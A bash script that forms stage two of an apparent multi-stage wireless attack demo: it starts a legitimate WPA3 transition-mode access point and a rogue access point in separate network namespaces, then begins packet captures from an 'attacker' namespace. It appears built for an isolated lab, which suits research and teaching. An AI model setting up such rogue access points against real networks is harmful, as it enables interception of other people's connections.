#!/usr/bin/env bash
# STAGE 2 — Start both APs + begin captures on both channels
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 2 — Start access points & begin capture"

# Start hostapd with the respective config in the matching namespace (background).
echo "[*] Starting legitimate transition AP ($IF_TGT, channel $CH_TARGET) ..."
ip netns exec "$NS_TGT" hostapd -B -t -f "$RUN_DIR/hostapd_tgt.log" "$DEMO_DIR/hostapd_target.conf"

echo "[*] Starting rogue AP ($IF_ROGUE, channel $CH_ROGUE) ..."
ip netns exec "$NS_ROGUE" hostapd -B -t -f "$RUN_DIR/hostapd_rogue.log" "$DEMO_DIR/hostapd_rogue.conf"

sleep 3

# Quick check whether both are running
if ! pgrep -a hostapd | grep -q hostapd_target.conf; then
  echo "[!] Target AP does not seem to be running. Log: $RUN_DIR/hostapd_tgt.log"; tail -n 20 "$RUN_DIR/hostapd_tgt.log" || true
fi
if ! pgrep -a hostapd | grep -q hostapd_rogue.conf; then
  echo "[!] Rogue AP does not seem to be running. Log: $RUN_DIR/hostapd_rogue.log"; tail -n 20 "$RUN_DIR/hostapd_rogue.log" || true
fi

# Captures: one monitor per channel (dumpcap/tshark in the attacker namespace)
echo "[*] Starting capture on channel $CH_TARGET -> $CAP_CH1"
ip netns exec "$NS_ATK" tshark -i "$IF_MON1" -w "$CAP_CH1" -q >/dev/null 2>&1 &
echo $! > "$RUN_DIR/tshark1.pid"

echo "[*] Starting capture on channel $CH_ROGUE -> $CAP_CH6"
ip netns exec "$NS_ATK" tshark -i "$IF_MON2" -w "$CAP_CH6" -q >/dev/null 2>&1 &
echo $! > "$RUN_DIR/tshark2.pid"

sleep 2
echo
echo "[+] Both APs are sending beacons, captures are running."
echo "    BSSID target: $(mac_in_ns "$NS_TGT" "$IF_TGT")"
echo "    BSSID rogue : $(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")"
echo
echo "    Continue with: sudo ./03_baseline_sae.sh"
